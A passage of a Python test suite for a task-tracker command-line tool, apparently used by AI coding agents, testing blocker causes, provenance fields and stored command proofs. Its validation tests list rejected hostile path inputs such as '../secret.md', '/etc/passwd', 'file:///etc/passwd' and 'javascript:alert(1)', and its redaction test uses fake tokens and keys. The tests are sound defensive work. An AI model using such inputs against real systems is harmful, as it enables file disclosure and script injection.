        r2 = self.tracker("next")
        self.assertEqual(r2.returncode, 0, r2.stderr)
        self.assertNotIn("not notified", r2.stderr)
        # 3. needs --send -> --kind log, accepts logged
        r3 = self.tracker("needs", "--all", "--send")
        self.assertEqual(r3.returncode, 0, r3.stderr)
        self.assertNotIn("not notified", r3.stderr)
        log = self.log("cn.log")
        self.assertIn("ARGS: --kind alert\nBLOCKED ", log)
        self.assertIn("ARGS: --kind log\nDEFAULT TAKEN ", log)
        self.assertIn("ARGS: --kind log\n", log)
        self.assertIn("questions wait for you", log)


class Cause(Sandbox):
    """T-179: `tracker block --cause <key>` marks rows blocked on the same outage so decision-bridge groups them into one card."""
    NOTES = HEADER + ["Notes"]

    def block(self, *extra, task="T-101", text="Update the billing card on the account", needs="founder"):
        cls = ["--class", "money"] if needs == "founder" else []
        why = ["--why", "money"] if needs == "founder" else []
        return self.tracker("block", task, text, "--needs", needs, *cls, "--default", "Wait until updated", *why, *extra)

    def test_179a_cause_valid_invalid_and_without_founder(self):
        self.put([row("T-101"), row("T-102"), row("T-103")], header=self.NOTES)
        for task, key in (("T-101", "billing"), ("T-102", "github-push:acme-app"), ("T-103", "a" * 60)):
            r = self.block("--cause", key, task=task)
            self.assertEqual(r.returncode, 0, (key, r.stderr))
            self.assertEqual(self.rows()[task]["Cause"], key)
        listed = {x["task"]: x["cause"] for x in json.loads(self.tracker("list", "--json").stdout)}
        self.assertEqual(listed, {"T-101": "billing", "T-102": "github-push:acme-app", "T-103": "a" * 60})
        shown = self.tracker("show", "T-101").stdout.splitlines()
        self.assertIn("Cause: billing", shown)
        self.assertIn(["Cause", "billing"], json.loads(self.tracker("show", "T-101", "--json").stdout)["columns"])

        # invalid keys and --needs stakeholder are refused with exit 2 and write nothing
        self.put([row("T-101")], header=self.NOTES)
        before = readf(os.path.join(self.fake, "tracker.csv"), "rb")
        for bad in ("", "Billing", "1bad", "-bad", "bad-", "bad:", "a--b", "a_b", "a b", "a" * 61):
            r = self.block("--cause", bad)
            self.assertEqual(r.returncode, 2, (bad, r.stdout, r.stderr))
            self.assertIn("--cause", r.stderr)
        r = self.block("--cause", "billing", needs="stakeholder")
        self.assertEqual(r.returncode, 2, r.stdout + r.stderr)
        self.assertIn("founder", r.stderr)
        self.assertEqual(readf(os.path.join(self.fake, "tracker.csv"), "rb"), before)

    def test_179b_cause_cleared_by_unblock_park_route_reopen_reblock_and_legacy_file_works(self):
        self.put([row("T-101"), row("T-102"), row("T-103"), row("T-104", status="Building", PR="#13")], header=self.NOTES)
        for task in ("T-101", "T-102", "T-103"):
            self.assertEqual(self.block("--cause", "billing", task=task).returncode, 0)
        # unblock clears Cause
        self.assertEqual(self.tracker("unblock", "T-101", "--note", "paid").returncode, 0)
        self.assertEqual(self.rows()["T-101"]["Cause"], "")
        # park clears Cause (and ASK_COLS)
        self.assertEqual(self.tracker("park", "T-102", "--note", "later").returncode, 0)
        self.assertEqual((self.rows()["T-102"]["Cause"], self.rows()["T-102"]["Default"]), ("", ""))
        # asking again without --cause clears Cause
        self.assertEqual(self.block(task="T-103").returncode, 0)
        self.assertEqual(self.rows()["T-103"]["Cause"], "")
        # route clears Cause
        writef(os.path.join(self.fake, "prs.json"), json.dumps([{"number": 13, "headRefName": "feat/t104-thing", "mergedAt": "2026-10-30T11:00:00Z", "body": "Part of T-104\n"}]))
        self.assertEqual(self.block("--cause", "billing", task="T-104").returncode, 0)
        self.assertEqual(self.rows()["T-104"]["Cause"], "billing")
        r = self.tracker("block", "T-104", "only the check on QA is left", "--needs", "founder")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((self.rows()["T-104"]["Status"], self.rows()["T-104"]["Cause"]), ("In review", ""))
        # reopen clears Cause on a parked row that somehow still carried one
        self.put([row("T-105", status="Parked", Blocker="parked 2026-12-10: later", Cause="billing")], header=HEADER + ["Cause", "Notes"])
        self.assertEqual(self.tracker("reopen", "T-105").returncode, 0)
        self.assertEqual(self.rows()["T-105"]["Cause"], "")
        # legacy file without Cause column keeps working
        self.put([row("T-106", status="Blocked", Blocker="needs founder: pick one?")], header=HEADER + ["Notes"])
        j = json.loads(self.tracker("list", "--json").stdout)
        self.assertEqual(j[0]["cause"], "")
        self.assertEqual(self.tracker("show", "T-106").returncode, 0)
        self.assertEqual(self.tracker("unblock", "T-106", "--note", "first").returncode, 0)


class Provenance(Sandbox):
    """T-208: `tracker doc`, `tracker built` and `tracker reviewed` record who planned, built and reviewed a task."""
    COLS = ["Doc", "Planned by", "Agent", "Reviewed by", "Rounds"]

    def puts(self):
        return self.log("gh.log").count("-X PUT")

    def claim_t101(self):
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        wt = re.search(r"worktree=(\S+)", r.stdout).group(1)
        gd = sh("git", "rev-parse", "--absolute-git-dir", cwd=wt)
        return os.path.join(gd, "tracker-claim")

    def test_208a_read_commands_do_not_add_columns_or_change_bytes(self):
        self.put([row("T-101", "Alpha"), row("T-102", "Beta", status="Done")], header=HEADER + ["Notes"])
        csvp = os.path.join(self.fake, "tracker.csv")
        before = readf(csvp, "rb")
        for cmd in (("list",), ("list", "--json"), ("next",), ("show", "T-101"), ("show", "T-101", "--json")):
            r = self.tracker(*cmd)
            self.assertEqual(r.returncode, 0, (cmd, r.stderr))
        self.assertEqual(self.puts(), 0)
        self.assertEqual(readf(csvp, "rb"), before)
        j = json.loads(self.tracker("list", "--json").stdout)
        for item in j:
            for k in ("doc", "planned_by", "agent", "reviewed_by", "rounds"):
                self.assertEqual(item[k], "", (item["task"], k))

    def test_208b_doc_sets_path_and_planner_and_validates_inputs(self):
        self.put([row("T-101", "Alpha", Updated="2026-12-01T10:00Z"),
                  row("T-102", "Beta", status="Done", Updated="2026-12-02T10:00Z")])
        cf = self.claim_t101()
        claim_before = readf(cf, "rb")
        held_holder = self.rows()["T-101"]["Holder"]
        held_updated = self.rows()["T-101"]["Updated"]

        r = self.tracker("doc", "T-101", "--path", "docs/plans/t208.md", "--by", "agy/helium-high@server")
        self.assertEqual(r.returncode, 0, r.stderr)
        header = readf(os.path.join(self.fake, "tracker.csv")).splitlines()[0].split(",")
        for c in self.COLS:
            self.assertEqual(header.count(c), 1, (c, header))
        got = self.rows()["T-101"]
        self.assertEqual((got["Doc"], got["Planned by"]), ("docs/plans/t208.md", "agy/helium-high@server"))
        self.assertEqual((got["Status"], got["Holder"]), ("Claimed", held_holder))
        self.assertRegex(got["Updated"], r"^\d{4}-\d\d-\d\dT\d\d:\d\dZ$")
        self.assertEqual(readf(cf, "rb"), claim_before)

        # works on a closed row, accepts https URL, and moves Updated when path or planner changes
        r = self.tracker("doc", "T-102", "--path", "https://example.com/plans/t102", "--by", "agy")
        self.assertEqual(r.returncode, 0, r.stderr)
        got2 = self.rows()["T-102"]
        self.assertEqual((got2["Doc"], got2["Planned by"], got2["Status"], got2["Holder"]),
                         ("https://example.com/plans/t102", "agy/unknown@unknown", "Done", ""))
        self.assertNotEqual(got2["Updated"], "2026-12-02T10:00Z")

        # idempotent repeat without --touch does not PUT again
        n = self.puts()
        r = self.tracker("doc", "T-102", "--path", "https://example.com/plans/t102", "--by", "agy/unknown@unknown")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.puts(), n)

        # --touch stamps Updated even when path and planner are unchanged (Status and Holder untouched)
        self.put([row("T-101", "Alpha", status="Claimed", Holder=held_holder, Updated="2026-12-01T10:00Z",
                      Doc="docs/plans/t208.md", **{"Planned by": "agy/helium-high@server"})],
                 header=HEADER + self.COLS)
        r_touch = self.tracker("doc", "T-101", "--path", "docs/plans/t208.md", "--by", "agy/helium-high@server", "--touch")
        self.assertEqual(r_touch.returncode, 0, r_touch.stderr)
        got_t = self.rows()["T-101"]
        self.assertEqual((got_t["Status"], got_t["Holder"]), ("Claimed", held_holder))
        self.assertNotEqual(got_t["Updated"], "2026-12-01T10:00Z")
        n = self.puts()

        # invalid paths and unknown task exit 2 without writing
        for bad in ("", "../secret.md", "docs/../a.md", "docs/a..b.md", "has space.md", "tab\there.md",
                    "/etc/passwd", "http://example.com/plan", "file:///etc/passwd", "javascript:alert(1)",
                    "https://", "a" * 301):
            r = self.tracker("doc", "T-101", "--path", bad, "--by", "agy")
            self.assertEqual(r.returncode, 2, (bad, r.stdout, r.stderr))
            self.assertEqual(len(r.stderr.strip().splitlines()), 1, (bad, r.stderr))
        self.assertEqual(self.tracker("doc", "T-999", "--path", "a.md", "--by", "agy").returncode, 2)
        self.assertEqual(self.puts(), n)

    def test_208c_built_appends_when_not_last_and_keeps_max_round(self):
        self.put([row("T-101", "Alpha", Updated="2026-12-01T10:00Z"),
                  row("T-102", "Beta", status="Done", Updated="2026-12-02T10:00Z"),
                  row("T-103", "Existing Agent", Agent="claude/opus@vps", Updated="2026-12-03T10:00Z"),
                  row("T-104", "Fresh", Updated="2026-12-04T10:00Z")],
                 header=HEADER + ["Agent"])
        r = self.tracker("claim", "T-101", env={"TRACKER_AGENT": "init"})
        self.assertEqual(r.returncode, 0, r.stderr)
        wt = re.search(r"worktree=(\S+)", r.stdout).group(1)
        cf = os.path.join(sh("git", "rev-parse", "--absolute-git-dir", cwd=wt), "tracker-claim")
        claim_before = readf(cf, "rb")
        held_holder = self.rows()["T-101"]["Holder"]
        held_updated = self.rows()["T-101"]["Updated"]

        self.assertEqual(self.tracker("built", "T-101", "--agent", "agy@server", "--round", "1").returncode, 0)
        self.assertEqual((self.rows()["T-101"]["Agent"], self.rows()["T-101"]["Rounds"]),
                         ("init@laptop, agy/unknown@server", "1"))
        # repeating the last entry does not duplicate it; round can go up
        self.assertEqual(self.tracker("built", "T-101", "--agent", "agy/unknown@server", "--round", "2").returncode, 0)
        self.assertEqual((self.rows()["T-101"]["Agent"], self.rows()["T-101"]["Rounds"]),
                         ("init@laptop, agy/unknown@server", "2"))
        # different agent appends; lower round never lowers Rounds
        self.assertEqual(self.tracker("built", "T-101", "--agent", "codex/gpt-5@mac", "--round", "1").returncode, 0)
        self.assertEqual((self.rows()["T-101"]["Agent"], self.rows()["T-101"]["Rounds"]),
                         ("init@laptop, agy/unknown@server, codex/gpt-5@mac", "2"))
        # earlier agent returning (not last) appends again
        self.assertEqual(self.tracker("built", "T-101", "--agent", "agy@server", "--round", "3").returncode, 0)
        self.assertEqual((self.rows()["T-101"]["Agent"], self.rows()["T-101"]["Rounds"]),
                         ("init@laptop, agy/unknown@server, codex/gpt-5@mac, agy/unknown@server", "3"))
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["Holder"], got["Updated"]), ("Claimed", held_holder, held_updated))
        self.assertEqual(readf(cf, "rb"), claim_before)

        # starting from empty Agent
        self.assertEqual(self.tracker("built", "T-104", "--agent", "agy@server", "--round", "1").returncode, 0)
        self.assertEqual((self.rows()["T-104"]["Agent"], self.rows()["T-104"]["Rounds"]), ("agy/unknown@server", "1"))

        # existing Agent column is not duplicated in header
        header = readf(os.path.join(self.fake, "tracker.csv")).splitlines()[0].split(",")
        self.assertEqual(header.count("Agent"), 1, header)
        # closed row works
        self.assertEqual(self.tracker("built", "T-102", "--agent", "claude/opus[1m]@vps", "--round", "99").returncode, 0)
        self.assertEqual((self.rows()["T-102"]["Agent"], self.rows()["T-102"]["Rounds"], self.rows()["T-102"]["Updated"]),
                         ("claude/opus[1m]@vps", "99", "2026-12-02T10:00Z"))
        # existing value kept
        self.assertEqual(self.tracker("built", "T-103", "--agent", "agy/helium@server", "--round", "1").returncode, 0)
        self.assertEqual(self.rows()["T-103"]["Agent"], "claude/opus@vps, agy/helium@server")

        # invalid rounds and unknown task exit 2 without writing
        n = self.puts()
        for bad in ("0", "-1", "100", "two", "1.5", ""):
            r = self.tracker("built", "T-101", "--agent", "agy", "--round", bad)
            self.assertEqual(r.returncode, 2, (bad, r.stdout, r.stderr))
            self.assertEqual(len(r.stderr.strip().splitlines()), 1, (bad, r.stderr))
        self.assertEqual(self.tracker("built", "T-999", "--agent", "agy", "--round", "1").returncode, 2)
        self.assertEqual(self.puts(), n)

    def test_208d_reviewed_truncates_sha_dedups_and_validates(self):
        self.put([row("T-101", "Alpha", Updated="2026-12-01T10:00Z"),
                  row("T-102", "Beta", status="Done", Updated="2026-12-02T10:00Z")])
        cf = self.claim_t101()
        claim_before = readf(cf, "rb")
        held_holder = self.rows()["T-101"]["Holder"]
        held_updated = self.rows()["T-101"]["Updated"]

        r = self.tracker("reviewed", "T-101", "--agent", "claude/opus@vps", "--verdict", "fail", "--sha", "ABCDEF1234567890")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.rows()["T-101"]["Reviewed by"], "claude/opus@vps fail abcdef1")
        # second review appends
        self.assertEqual(self.tracker("reviewed", "T-101", "--agent", "codex", "--verdict", "pass", "--sha", "1234567").returncode, 0)
        self.assertEqual(self.rows()["T-101"]["Reviewed by"],
                         "claude/opus@vps fail abcdef1, codex/unknown@unknown pass 1234567")
        # same entry twice is written once (and does not PUT)
        n = self.puts()
        self.assertEqual(self.tracker("reviewed", "T-101", "--agent", "claude/opus@vps", "--verdict", "fail", "--sha", "abcdef1").returncode, 0)
        self.assertEqual(self.rows()["T-101"]["Reviewed by"],
                         "claude/opus@vps fail abcdef1, codex/unknown@unknown pass 1234567")
        self.assertEqual(self.puts(), n)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["Holder"], got["Updated"]), ("Claimed", held_holder, held_updated))
        self.assertEqual(readf(cf, "rb"), claim_before)

        # works on closed row with 40-char sha
        r = self.tracker("reviewed", "T-102", "--agent", "agy@server", "--verdict", "pass", "--sha", "a" * 40)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((self.rows()["T-102"]["Reviewed by"], self.rows()["T-102"]["Updated"]),
                         ("agy/unknown@server pass aaaaaaa", "2026-12-02T10:00Z"))

        # invalid sha, verdict, unknown task exit 2 without writing
        n = self.puts()
        for bad_sha in ("", "abc123", "a" * 41, "zzzzzzz", "abc123g"):
            r = self.tracker("reviewed", "T-101", "--agent", "agy", "--verdict", "pass", "--sha", bad_sha)
            self.assertEqual(r.returncode, 2, (bad_sha, r.stdout, r.stderr))
            self.assertEqual(len(r.stderr.strip().splitlines()), 1, (bad_sha, r.stderr))
        r = self.tracker("reviewed", "T-101", "--agent", "agy", "--verdict", "maybe", "--sha", "abcdef1")
        self.assertEqual(r.returncode, 2)
        self.assertEqual(self.tracker("reviewed", "T-999", "--agent", "agy", "--verdict", "pass", "--sha", "abcdef1").returncode, 2)
        self.assertEqual(self.puts(), n)

    def test_208e_agent_name_rules(self):
        self.put([row("T-101", "Alpha")])
        good = (("agy/helium-high@server", "agy/helium-high@server"),
                ("agy", "agy/unknown@unknown"),
                ("agy@server", "agy/unknown@server"),
                ("agy/helium-high", "agy/helium-high@unknown"),
                ("claude/opus[1m]_2.0@vps-1", "claude/opus[1m]_2.0@vps-1"))
        for raw, norm in good:
            r = self.tracker("doc", "T-101", "--path", "a.md", "--by", raw)
            self.assertEqual(r.returncode, 0, (raw, r.stderr))
            self.assertEqual(self.rows()["T-101"]["Planned by"], norm)

        n = self.puts()
        bad = ("", "a,b", "a b", " agy", "agy ", "a\nb", "a\tb", "a\x1fb", "a\x7fb",
               "agy/", "/model@server", "agy@", "@server", "a/b/c@d", "a@b@c", "a:b@c", "a$b@c")
        for raw in bad:
            r = self.tracker("doc", "T-101", "--path", "a.md", "--by", raw)
            self.assertEqual(r.returncode, 2, (repr(raw), r.stdout, r.stderr))
            self.assertEqual(len(r.stderr.strip().splitlines()), 1, (repr(raw), r.stderr))
        mod = load_module()
        with self.assertRaises(mod.Fail) as cm:
            mod.norm_agent("a\x00b")
        self.assertEqual(cm.exception.code, 2)
        self.assertEqual(self.puts(), n)

    def test_208f_claim_keeps_existing_agent_and_appends_new_one(self):
        self.branch_on_remote("feat/t101-thing", 9)
        self.put([row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-thing", Updated=ago(9), Agent="agy/helium@server")],
                 header=HEADER + ["Agent"])
        r = self.tracker("claim", "T-101", env={"TRACKER_AGENT": "codex"})
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.rows()["T-101"]["Agent"], "agy/helium@server, codex@laptop")

    def test_208g_set_refuses_all_five_with_right_subcommand(self):
        # both before and after columns exist
        for header in (HEADER, HEADER + self.COLS):
            self.put([row("T-101", "Alpha")], header=header)
            n = self.puts()
            for field, subcmd in (("Doc", "doc"), ("Planned by", "doc"), ("Agent", "built"),
                                  ("Reviewed by", "reviewed"), ("Rounds", "built"), ("planned by", "doc")):
                r = self.tracker("set", "T-101", "--field", field, "--value", "x")
                self.assertEqual(r.returncode, 2, (field, header, r.stdout, r.stderr))
                self.assertEqual(len(r.stderr.strip().splitlines()), 1, (field, r.stderr))
                self.assertIn(f"tracker {subcmd}", r.stderr, (field, r.stderr))
            self.assertEqual(self.puts(), n)

    def test_208h_show_and_list_json_surface_the_five(self):
        self.put([row("T-101", "Alpha"), row("T-102", "Beta")])
        self.assertEqual(self.tracker("doc", "T-101", "--path", "docs/a.md", "--by", "agy/helium@server").returncode, 0)
        self.assertEqual(self.tracker("built", "T-101", "--agent", "codex/gpt@vps", "--round", "2").returncode, 0)
        self.assertEqual(self.tracker("reviewed", "T-101", "--agent", "claude/opus@vps", "--verdict", "pass", "--sha", "1234567890").returncode, 0)

        shown = self.tracker("show", "T-101").stdout.splitlines()
        for line in ("Doc: docs/a.md", "Planned by: agy/helium@server", "Agent: codex/gpt@vps",
                     "Reviewed by: claude/opus@vps pass 1234567", "Rounds: 2"):
            self.assertIn(line, shown)
        shown_empty = self.tracker("show", "T-102").stdout.splitlines()
        for name in self.COLS:
            self.assertFalse(any(l.startswith(f"{name}:") for l in shown_empty), (name, shown_empty))

        j = {x["task"]: x for x in json.loads(self.tracker("list", "--json").stdout)}
        self.assertEqual((j["T-101"]["doc"], j["T-101"]["planned_by"], j["T-101"]["agent"],
                          j["T-101"]["reviewed_by"], j["T-101"]["rounds"]),
                         ("docs/a.md", "agy/helium@server", "codex/gpt@vps",
                          "claude/opus@vps pass 1234567", "2"))
        self.assertEqual((j["T-102"]["doc"], j["T-102"]["planned_by"], j["T-102"]["agent"],
                          j["T-102"]["reviewed_by"], j["T-102"]["rounds"]),
                         ("", "", "", "", ""))

    def test_208i_custom_column_names_still_load(self):
        custom = ["ID", "Name", "State", "Deps", "Area", "Who", "Where", "Job", "Ref", "Pull", "Why", "After", "When"]
        self.conf_extra = ("ID_COL=ID\nTITLE_COL=Name\nSTATUS_COL=State\nDEPS_COL=Deps\nORDER_COLS=Area\n"
                           "COL_HOLDER=Who\nCOL_ENVIRONMENT=Where\nCOL_RUN=Job\nCOL_BRANCH=Ref\nCOL_PR=Pull\n"
                           "COL_BLOCKER=Why\nCOL_NEXT_STEP=After\nCOL_UPDATED=When\n")
        self.write_conf()
        writef(os.path.join(self.fake, "tracker.csv"), render(
            [{"ID": "T-101", "Name": "Custom", "State": "Not started", "Area": "A1"}], header=custom))
        before = readf(os.path.join(self.fake, "tracker.csv"), "rb")
        for cmd in (("list", "--json"), ("next",), ("show", "T-101")):
            r = self.tracker(*cmd)
            self.assertEqual(r.returncode, 0, (cmd, r.stderr))
        self.assertEqual(readf(os.path.join(self.fake, "tracker.csv"), "rb"), before)
        j = json.loads(self.tracker("list", "--json").stdout)
        self.assertEqual((j[0]["task"], j[0]["doc"], j[0]["planned_by"], j[0]["agent"], j[0]["reviewed_by"], j[0]["rounds"]),
                         ("T-101", "", "", "", "", ""))

    def test_208j_help_lists_new_subcommands(self):
        r = subprocess.run([sys.executable, TRACKER, "--help"], capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        for name in ("doc", "built", "reviewed"):
            self.assertIn(name, r.stdout)
            rh = subprocess.run([sys.executable, TRACKER, name, "--help"], capture_output=True, text=True)
            self.assertEqual(rh.returncode, 0, rh.stderr)
            self.assertTrue(rh.stdout.strip())


class ProofAndVerification(Sandbox):
    """T-209: prove, verified done/beat/note/founder-said/show/sync."""
    NOTES = HEADER + ["Notes"]

    def prove(self, task, *cmd, cwd=None, timeout=None, who="A", env=None):
        e = {**self.env, "TRACKER_ENV": "laptop" if who == "A" else "vps", "TRACKER_RUN": "run" + who, **(env or {})}
        conf = os.path.join(self.d, "conf", f"proj-{who.lower()}.conf")
        argv = [sys.executable, TRACKER, "prove", task, "--conf", conf]
        if cwd is not None:
            argv += ["--cwd", cwd]
        if timeout is not None:
            argv += ["--timeout", str(timeout)]
        argv += ["--", *cmd]
        return subprocess.run(argv, cwd=os.path.join(self.d, "cwd"), env=e, capture_output=True, text=True)

    def proofs_of(self, task, project="proj-a"):
        p = os.path.join(self.fake, "proofs", project, f"{task}.jsonl")
        if not os.path.exists(p):
            return []
        return [json.loads(line) for line in readf(p).splitlines() if line.strip()]

    def test_209_01_prove_stores_masked_json_and_handles_fail_and_timeout(self):
        self.put([row("T-101", "Alpha")], header=self.NOTES)
        repo = self.clones["a"]
        head = sh("git", "rev-parse", "HEAD", cwd=repo)
        # passing command in clean git repo with 25 lines and a long line (>300 chars)
        script = "for i in range(25): print(f'line-{i}: ' + ('x' * 350 if i == 24 else 'ok'))"
        r = self.prove("T-101", sys.executable, "-c", script, cwd=repo)
        self.assertEqual(r.returncode, 0, r.stderr)
        pid = r.stdout.strip()
        self.assertRegex(pid, r"^p-[0-9a-f]{8}$")
        entries = self.proofs_of("T-101")
        self.assertEqual(len(entries), 1)
        e0 = entries[0]
        self.assertEqual((e0["id"], e0["task"], e0["exit"], e0["commit"], e0["dirty"]),
                         (pid, "T-101", 0, head, False))
        self.assertIsInstance(e0["seconds"], (int, float))
        self.assertTrue(e0["at"] and e0["host"] and e0["actor"])
        self.assertEqual(len(e0["tail"]), 20)
        self.assertTrue(all(len(line) <= 300 for line in e0["tail"]))
        self.assertTrue(e0["tail"][0].startswith("line-5:"))

        # dirty git repo sets dirty=True
        writef(os.path.join(repo, "untracked.tmp"), "wip")
        self.assertEqual(self.prove("T-101", sys.executable, "-c", "print('x')", cwd=repo).returncode, 0)
        self.assertFalse(self.proofs_of("T-101")[-1]["dirty"])  # a stray untracked file is not a change to the code
        subprocess.run(["git", "-C", repo, "add", "untracked.tmp"], check=True)
        r_dirty = self.prove("T-101", sys.executable, "-c", "print('dirty')", cwd=repo)
        self.assertEqual(r_dirty.returncode, 0, r_dirty.stderr)
        self.assertTrue(self.proofs_of("T-101")[-1]["dirty"])
        ok, why = load_module().proof_usable_for_pr({}, self.proofs_of("T-101")[-1], {"mergeCommit": {"oid": e0["commit"]}}, cwd=repo)
        self.assertFalse(ok)
        self.assertIn("uncommitted", why)
        subprocess.run(["git", "-C", repo, "reset", "-q"], check=True)
        os.remove(os.path.join(repo, "untracked.tmp"))

        # non-git dir has commit=None, dirty=False; fake token + email + phone are masked in cmd and tail
        fake_ghp = "ghp_" + "a1b2c3d4e5" * 3 + "123456"
        fake_bot = "123456789:" + "AbCdEf0123456789_-AbCdEf01234567890"
        fake_mail = "person.name@example.invalid"
        fake_phone = "+1-555-019-2834"
        fake_sk = "sk-" + "z9y8x7w6v5u4t3s2r1"
        r_mask = self.prove(
            "T-101", sys.executable, "-c",
            "import sys; print('out', sys.argv[1], 'Bearer topsecretval', 'API_KEY=mysecret123', 'password=pw999')",
            f"{fake_ghp} {fake_bot} {fake_mail} {fake_phone} {fake_sk}",
            cwd=os.path.join(self.d, "cwd"),
        )
        self.assertEqual(r_mask.returncode, 0, r_mask.stderr)
        em = self.proofs_of("T-101")[-1]
        self.assertIsNone(em["commit"])
        self.assertFalse(em["dirty"])
        raw_blob = json.dumps(em)
        for secret in (fake_ghp, fake_bot, fake_mail, fake_phone, fake_sk, "topsecretval", "mysecret123", "pw999"):
            self.assertNotIn(secret, raw_blob, f"leaked {secret}")

        # failing command stores exit code and exits 1
        r_fail = self.prove("T-101", sys.executable, "-c", "import sys; print('boom'); sys.exit(3)", cwd=os.path.join(self.d, "cwd"))
        self.assertEqual(r_fail.returncode, 1)
        self.assertRegex(r_fail.stdout.strip(), r"^p-[0-9a-f]{8}$")
        self.assertEqual(self.proofs_of("T-101")[-1]["exit"], 3)

        # timed-out command kills process group, stores exit="timeout" and exits 1
        r_to = self.prove("T-101", "sh", "-c", "sleep 30", cwd=os.path.join(self.d, "cwd"), timeout=1)
        self.assertEqual(r_to.returncode, 1)
        self.assertRegex(r_to.stdout.strip(), r"^p-[0-9a-f]{8}$")
        self.assertEqual(self.proofs_of("T-101")[-1]["exit"], "timeout")

        # normal exit kills background child holding stdout open without hanging
        pidfile = os.path.join(self.d, "bg.pid")
        t0 = time.monotonic()
        r_bg = self.prove("T-101", "sh", "-c", f"sleep 30 & echo $! > {pidfile}; echo bg-done",
                          cwd=os.path.join(self.d, "cwd"), timeout=5)
        elapsed = time.monotonic() - t0
        self.assertEqual(r_bg.returncode, 0, r_bg.stderr)
        self.assertLess(elapsed, 4.0)
        self.assertIn("bg-done", self.proofs_of("T-101")[-1]["tail"])
        bg_pid = int(readf(pidfile).strip())
        with self.assertRaises(ProcessLookupError):
            os.kill(bg_pid, 0)

    def test_209_02_done_pr_refuses_unmerged_and_gh_unreachable(self):
        self.put([row("T-101", "Held"), row("T-102", "Unheld")])
        self.assertEqual(self.tracker("claim", "T-101").returncode, 0)
        wt = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-held")
        writef(os.path.join(self.fake, "pr_views.json"), json.dumps({
            "acme/app#20": {"number": 20, "state": "OPEN", "mergedAt": None, "mergeCommit": None,
                            "body": "Closes T-101", "headRefName": "feat/t101-held"},
            "acme/app#21": {"number": 21, "state": "MERGED", "mergedAt": "2026-10-30T10:00:00Z", "mergeCommit": {"oid": "a" * 40},
                            "body": "Closes T-102", "headRefName": "feat/t102-unheld"},
        }))
        # refusal: unmerged PR on held row -> exit 2
        r1 = self.tracker("done", "T-101", "--pr", "20", cwd=wt)
        self.assertEqual(r1.returncode, 2, r1.stdout + r1.stderr)
        self.assertEqual(self.rows()["T-101"]["Status"], "Claimed")
        # refusal: unmerged PR on unheld row -> exit 2
        r2 = self.tracker("done", "T-102", "--pr", "20")
        self.assertEqual(r2.returncode, 2, r2.stdout + r2.stderr)
        self.assertEqual(self.rows()["T-102"]["Status"], "Not started")
        # refusal: GitHub unreachable -> exit 2 with message, never assumes
        writef(os.path.join(self.fake, "pr.fail"), "")
        r3 = self.tracker("done", "T-102", "--pr", "21")
        self.assertEqual(r3.returncode, 2, r3.stdout + r3.stderr)
        self.assertIn("GitHub", r3.stderr)
        self.assertEqual(self.rows()["T-102"]["Status"], "Not started")
        os.remove(os.path.join(self.fake, "pr.fail"))
        # pass: merged PR with no check -> exit 0, Done (no proof stored)
        r4 = self.tracker("done", "T-102", "--pr", "21")
        self.assertEqual(r4.returncode, 0, r4.stderr)
        self.assertEqual(r4.stdout.strip(), "done T-102 (no proof stored)")
        self.assertEqual(self.rows()["T-102"]["Status"], "Done")

    def test_209_03_done_pr_check_waiting_no_check_and_bad_proof(self):
        repo = self.clones["a"]
        base_sha = sh("git", "rev-parse", "HEAD", cwd=repo)
        writef(os.path.join(repo, "code.py"), "print(1)\n")
        sh("git", "add", "code.py", cwd=repo)
        sh("git", "commit", "-qm", "merge pr 30", cwd=repo)
        merge_sha = sh("git", "rev-parse", "HEAD", cwd=repo)

        self.put([row("T-101", "With check"), row("T-102", "No check none"), row("T-103", "Waiting Left"),
                  row("T-104", "No check na"), row("T-105", "No check dash"), row("T-106", "No check nothing")], header=self.NOTES)
        writef(os.path.join(self.fake, "pr_views.json"), json.dumps({
            "acme/app#30": {"number": 30, "state": "MERGED", "mergedAt": "2026-10-30T10:00:00Z",
                            "mergeCommit": {"oid": merge_sha},
                            "body": "Closes T-101\n\nVerify after deploy: check /health returns 200\n",
                            "headRefName": "feat/t101-code"},
            "acme/app#31": {"number": 31, "state": "MERGED", "mergedAt": "2026-10-30T10:00:00Z",
                            "mergeCommit": {"oid": merge_sha}, "body": "Closes T-102\nVerify after deploy: none\n",
                            "headRefName": "feat/t102-none"},
            "acme/app#32": {"number": 32, "state": "MERGED", "mergedAt": "2026-10-30T10:00:00Z",
                            "mergeCommit": {"oid": merge_sha}, "body": "Closes T-103\nLeft: prod rows verified after deploy\n",
                            "headRefName": "feat/t103-left"},
            "acme/app#34": {"number": 34, "state": "MERGED", "mergedAt": "2026-10-30T10:00:00Z",
                            "mergeCommit": {"oid": merge_sha}, "body": "Closes T-104\nVerify after deploy: n/a\n",
                            "headRefName": "feat/t104-na"},
            "acme/app#35": {"number": 35, "state": "MERGED", "mergedAt": "2026-10-30T10:00:00Z",
                            "mergeCommit": {"oid": merge_sha}, "body": "Closes T-105\nVerify after deploy: -\n",
                            "headRefName": "feat/t105-dash"},
            "acme/app#36": {"number": 36, "state": "MERGED", "mergedAt": "2026-10-30T10:00:00Z",
                            "mergeCommit": {"oid": merge_sha}, "body": "Closes T-106\nVerify after deploy: nothing\n",
                            "headRefName": "feat/t106-nothing"},
        }))
        # check + no proof -> Waiting with PR body's "Verify after deploy" text, exit 0
        r = self.tracker("done", "T-101", "--pr", "30")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("tracker prove T-101", r.stdout)
        got = self.rows()["T-101"]
        self.assertEqual(got["Status"], "Waiting")
        self.assertEqual(got["Next step"], "verify after deploy: check /health returns 200")

        # check + bad explicit proof (stale commit) -> stays Waiting, exit 0
        sh("git", "checkout", "-q", base_sha, cwd=repo)
        p_stale = self.prove("T-101", sys.executable, "-c", "print('old')", cwd=repo).stdout.strip()
        r_stale = self.tracker("done", "T-101", "--pr", "30", "--proof", p_stale, "--cwd", repo)
        self.assertEqual(r_stale.returncode, 0, r_stale.stderr)
